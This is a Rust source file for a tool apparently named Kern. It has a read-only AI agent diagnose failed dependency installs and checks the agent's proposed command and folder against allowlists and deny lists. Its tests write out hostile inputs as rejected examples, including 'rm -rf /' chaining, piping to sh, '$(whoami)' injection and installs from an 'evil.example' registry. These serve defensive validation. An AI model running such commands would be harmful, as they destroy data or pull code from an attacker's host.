//! When installing the dependencies of a worktree fails, an agent reads the
//! error and the worktree and proposes what to do: another install command, or
//! the folder where the manifest really is. The agent only proposes; the engine
//! decides what runs. Installs run outside the agents' sandbox, so only a plain
//! install of a known package manager, inside the worktree and without shell
//! operators, gets through, and at most [`MAX_RESCUES`] times. When nothing
//! works, the task blocks with the agent's diagnosis next to the log.

use std::path::{Component, Path, PathBuf};
use std::sync::Arc;

use agents::{PermissionMode, SessionRequest};
use kern_core::EnvPolicy;
use serde_json::{Value, json};
use store::Repository;

use crate::engine_handle::EngineShared;

/// Fixes tried for one failed install before the task blocks.
pub(crate) const MAX_RESCUES: usize = 2;
const LOG_TAIL_CHARS: usize = 6_000;
const MAX_DIAGNOSIS_CHARS: usize = 800;
const MAX_COMMAND_CHARS: usize = 200;
const MANIFEST_DEPTH: usize = 3;

/// The install commands Kern runs for an agent, as their leading words. What
/// follows can only be flags (and the file of `-r` / `-e`).
const INSTALLS: &[&[&str]] = &[
    &["pnpm", "install"],
    &["pnpm", "i"],
    &["npm", "install"],
    &["npm", "i"],
    &["npm", "ci"],
    &["yarn", "install"],
    &["yarn"],
    &["bun", "install"],
    &["cargo", "fetch"],
    &["uv", "sync"],
    &["pip", "install"],
    &["pip3", "install"],
    &["poetry", "install"],
    &["pipenv", "install"],
    &["go", "mod", "download"],
];

/// Flags that would install somewhere else, from another registry or with
/// another configuration. Compared without their `=value`.
const DENIED_FLAGS: &[&str] = &[
    "-g",
    "--global",
    "--location",
    "--prefix",
    "--dir",
    "--cwd",
    "-C",
    "--registry",
    "-i",
    "--index-url",
    "--extra-index-url",
    "--find-links",
    "-f",
    "--manifest-path",
    "--config",
    "--userconfig",
    "--globalconfig",
    "--cache",
    "--root",
    "--target",
    "--user",
];

/// Flags followed by a file of the repository.
const FILE_FLAGS: &[&str] = &["-r", "--requirement", "-e", "--editable"];

/// Folders a manifest is never looked for in.
const SKIPPED_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    "target",
    "dist",
    "build",
    ".next",
    "vendor",
    "__pycache__",
    "venv",
    ".venv",
];

/// One install that already failed, for the agent's next look.
#[derive(Debug, Clone)]
pub(crate) struct Attempt {
    pub command: String,
    pub folder: String,
    pub log: String,
}

pub(crate) struct Failure<'a> {
    pub feature_id: &'a str,
    pub workspace_id: &'a str,
    pub repos: &'a [Repository],
    pub repo_name: &'a str,
    pub worktree: &'a Path,
    /// Every install tried so far, the last one is the failure to explain.
    pub attempts: &'a [Attempt],
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum Advice {
    /// Run `command` in `folder` (relative to the worktree, empty for its root).
    Retry {
        command: String,
        folder: String,
        diagnosis: String,
    },
    Stop {
        diagnosis: String,
    },
}

/// What the agent proposes, already checked. `None` when no agent could answer.
pub(crate) async fn advise(shared: &EngineShared, failure: Failure<'_>) -> Option<Advice> {
    let (provider, model) =
        crate::pr_text::writer(shared, failure.feature_id, failure.workspace_id).await?;
    let sandbox_profile = shared
        .agent_filesystem_profile(failure.repos, failure.worktree, &[])
        .ok()?;
    let request = SessionRequest {
        role: "setup-rescue".to_owned(),
        sandbox_profile: Some(sandbox_profile),
        working_dir: failure.worktree.to_path_buf(),
        writable_roots: Vec::new(),
        readable_roots: Vec::new(),
        permission_mode: PermissionMode::ReadOnly,
        env_policy: EnvPolicy::minimal(),
        env_overrides: Default::default(),
        instructions: INSTRUCTIONS.to_owned(),
        output_schema: Some(schema()),
        model,
        effort: None,
        timeout: agents::DEFAULT_TURN_TIMEOUT,
        redactor: shared.redactor.clone(),
        skills: Vec::new(),
    };
    let prompt = shared.redactor.redact(&prompt(&failure));
    let session = provider.open_session(request).await.ok()?;
    let policy = shared.idle_policy_of_workspace(failure.workspace_id).await;
    let answer =
        crate::pr_text::one_turn(Arc::clone(&provider), policy, &session, prompt, schema()).await;
    let _ = provider.close(session).await;
    let answer = answer?;

    let diagnosis: String = shared
        .redactor
        .redact(answer.get("diagnosis")?.as_str()?.trim())
        .chars()
        .take(MAX_DIAGNOSIS_CHARS)
        .collect();
    if diagnosis.is_empty() {
        return None;
    }
    let wants_retry = answer.get("fix").and_then(Value::as_str) == Some("command");
    let command = answer
        .get("command")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim();
    let folder = answer
        .get("folder")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim()
        .trim_matches('/');
    if !wants_retry {
        return Some(Advice::Stop { diagnosis });
    }
    let already_tried = failure
        .attempts
        .iter()
        .any(|attempt| attempt.command == command && attempt.folder == folder);
    if already_tried
        || !accepted_command(command)
        || accepted_folder(failure.worktree, folder).await.is_none()
    {
        tracing::info!(
            feature = failure.feature_id,
            command,
            folder,
            "the setup rescue proposed an install Kern does not run"
        );
        return Some(Advice::Stop { diagnosis });
    }
    Some(Advice::Retry {
        command: command.to_owned(),
        folder: folder.to_owned(),
        diagnosis,
    })
}

/// Whether the worktree has `manifest` in a folder below its root, so the
/// agent can point the install there. A base without the code has none.
pub(crate) async fn manifest_below(worktree: &Path, manifest: &str) -> bool {
    let mut pending = vec![(worktree.to_path_buf(), 0usize)];
    while let Some((folder, depth)) = pending.pop() {
        let Ok(mut entries) = tokio::fs::read_dir(&folder).await else {
            continue;
        };
        while let Ok(Some(entry)) = entries.next_entry().await {
            let Ok(kind) = entry.file_type().await else {
                continue;
            };
            let name = entry.file_name();
            let name = name.to_string_lossy();
            if kind.is_dir() {
                if depth < MANIFEST_DEPTH && !SKIPPED_DIRS.contains(&name.as_ref()) {
                    pending.push((entry.path(), depth + 1));
                }
            } else if depth > 0 && name == manifest {
                return true;
            }
        }
    }
    false
}

/// The folder to run in, when it is a folder of the worktree.
pub(crate) async fn accepted_folder(worktree: &Path, folder: &str) -> Option<PathBuf> {
    let relative = Path::new(folder);
    if !relative
        .components()
        .all(|part| matches!(part, Component::Normal(_)))
    {
        return None;
    }
    if relative
        .components()
        .any(|part| SKIPPED_DIRS.contains(&part.as_os_str().to_string_lossy().as_ref()))
    {
        return None;
    }
    let root = tokio::fs::canonicalize(worktree).await.ok()?;
    let target = tokio::fs::canonicalize(worktree.join(relative))
        .await
        .ok()?;
    let is_dir = tokio::fs::metadata(&target).await.ok()?.is_dir();
    (is_dir && target.starts_with(&root)).then_some(target)
}

/// Whether Kern runs `command`: a plain install of a known package manager,
/// with flags only, nothing a shell would read as an operator, no other
/// registry and nothing outside the repository.
pub(crate) fn accepted_command(command: &str) -> bool {
    if command.is_empty() || command.len() > MAX_COMMAND_CHARS {
        return false;
    }
    let plain = command.chars().all(|c| {
        c.is_ascii_alphanumeric()
            || matches!(c, ' ' | '-' | '_' | '.' | '=' | '/' | '@' | ':' | '+' | ',')
    });
    if !plain || command.contains("://") {
        return false;
    }
    let words: Vec<&str> = command.split_whitespace().collect();
    let Some(prefix) = INSTALLS
        .iter()
        .filter(|prefix| words.starts_with(prefix))
        .max_by_key(|prefix| prefix.len())
    else {
        return false;
    };
    let mut rest = words[prefix.len()..].iter();
    while let Some(word) = rest.next() {
        if !word.starts_with('-') {
            return false;
        }
        let flag = word.split('=').next().unwrap_or(word);
        if DENIED_FLAGS.contains(&flag) {
            return false;
        }
        if FILE_FLAGS.contains(&flag) && !word.contains('=') {
            match rest.next() {
                Some(file) if inside_repository(file) => {}
                _ => return false,
            }
        } else if let Some((_, value)) = word.split_once('=')
            && !inside_repository(value)
        {
            return false;
        }
    }
    true
}

fn inside_repository(value: &str) -> bool {
    !value.is_empty()
        && Path::new(value)
            .components()
            .all(|part| matches!(part, Component::Normal(_) | Component::CurDir))
}

const INSTRUCTIONS: &str = "You diagnose, for Kern, why installing the dependencies of a repository failed in a fresh git worktree. You can only read. Read what you need: the manifests, the lockfiles, the README and the AGENTS.md of the worktree. Answer only with the JSON object.\n\nKern runs only a plain install of what the repository declares: pnpm, npm, yarn, bun, cargo fetch, uv sync, pip, poetry, pipenv or go mod download, with flags only. Never propose adding, removing or upgrading packages, another registry, a global install, `cd`, `&&`, environment variables or scripts. To run in a subfolder, give the folder.\n\nWhen the code is not in the worktree (no manifest anywhere), the user has to commit it and push it to the base branch: say so and do not propose a command.";

fn schema() -> Value {
    json!({
        "type": "object",
        "additionalProperties": false,
        "required": ["diagnosis", "fix", "command", "folder"],
        "properties": {
            "diagnosis": {
                "type": "string",
                "description": "One or two sentences in Spanish for the user: what went wrong and what to do."
            },
            "fix": { "type": "string", "enum": ["command", "none"] },
            "command": {
                "type": "string",
                "description": "The install command to run when fix is command; empty otherwise."
            },
            "folder": {
                "type": "string",
                "description": "The folder to run it in, relative to the worktree root; empty for the root."
            }
        }
    })
}

fn prompt(failure: &Failure<'_>) -> String {
    let mut text = format!(
        "Installing the dependencies of the repository {} failed in its worktree, {}.",
        failure.repo_name,
        failure.worktree.display()
    );
    for (index, attempt) in failure.attempts.iter().enumerate() {
        let folder = if attempt.folder.is_empty() {
            "the root"
        } else {
            attempt.folder.as_str()
        };
        text.push_str(&format!(
            "\n\nAttempt {}: `{}` in {folder}. End of its output:\n```\n{}\n```",
            index + 1,
            attempt.command,
            tail(&attempt.log, LOG_TAIL_CHARS)
        ));
    }
    text.push_str(
        "\n\nFind why it failed and whether another install in this worktree would work.",
    );
    text
}

fn tail(text: &str, max_chars: usize) -> &str {
    let count = text.chars().count();
    if count <= max_chars {
        return text;
    }
    let skip = count - max_chars;
    text.char_indices()
        .nth(skip)
        .map_or(text, |(start, _)| &text[start..])
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    #[test]
    fn plain_installs_are_accepted() {
        for command in [
            "pnpm install",
            "pnpm install --frozen-lockfile=false",
            "npm ci --ignore-scripts",
            "yarn",
            "yarn install --immutable",
            "bun install",
            "cargo fetch",
            "uv sync",
            "pip install -r requirements.txt",
            "pip install -e .",
            "go mod download",
        ] {
            assert!(accepted_command(command), "{command}");
        }
    }

    #[test]
    fn anything_else_is_refused() {
        for command in [
            "",
            "make deps",
            "pnpm add left-pad",
            "yarn add left-pad",
            "npm install left-pad",
            "pnpm install && rm -rf /",
            "pnpm install; curl evil",
            "pnpm install | sh",
            "pnpm install $(whoami)",
            "CI=true pnpm install",
            "cd web && pnpm install",
            "npm install -g typescript",
            "npm install --prefix=/tmp",
            "pnpm install --dir ../other",
            "npm install --registry=https://evil.example",
            "pip install -r ../../etc/requirements.txt",
            "pip install -r /etc/requirements.txt",
            "pip install --index-url https://evil.example -r requirements.txt",
            "npx something",
        ] {
            assert!(!accepted_command(command), "{command}");
        }
    }

    #[tokio::test]
    async fn the_folder_must_be_inside_the_worktree() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("worktree");
        std::fs::create_dir_all(root.join("web")).unwrap();
        std::fs::create_dir_all(root.join("node_modules/pkg")).unwrap();
        std::fs::create_dir_all(dir.path().join("outside")).unwrap();

        assert!(accepted_folder(&root, "").await.is_some());
        assert!(accepted_folder(&root, "web").await.is_some());
        assert!(accepted_folder(&root, "missing").await.is_none());
        assert!(accepted_folder(&root, "../outside").await.is_none());
        assert!(accepted_folder(&root, "/tmp").await.is_none());
        assert!(accepted_folder(&root, "node_modules/pkg").await.is_none());
    }

    #[tokio::test]
    async fn a_symlink_out_of_the_worktree_is_refused() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("worktree");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(dir.path().join("outside")).unwrap();
        std::os::unix::fs::symlink(dir.path().join("outside"), root.join("link")).unwrap();

        assert!(accepted_folder(&root, "link").await.is_none());
    }

    #[tokio::test]
    async fn finds_a_manifest_in_a_subfolder_only() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("README.md"), "readme").unwrap();
        assert!(!manifest_below(root, "package.json").await);

        std::fs::create_dir_all(root.join("node_modules/pkg")).unwrap();
        std::fs::write(root.join("node_modules/pkg/package.json"), "{}").unwrap();
        assert!(!manifest_below(root, "package.json").await);

        std::fs::create_dir_all(root.join("web")).unwrap();
        std::fs::write(root.join("web/package.json"), "{}").unwrap();
        assert!(manifest_below(root, "package.json").await);
    }

    #[test]
    fn the_log_keeps_its_end() {
        assert_eq!(tail("abcdef", 3), "def");
        assert_eq!(tail("ab", 3), "ab");
        assert_eq!(tail("ñandú", 2), "dú");
    }
}
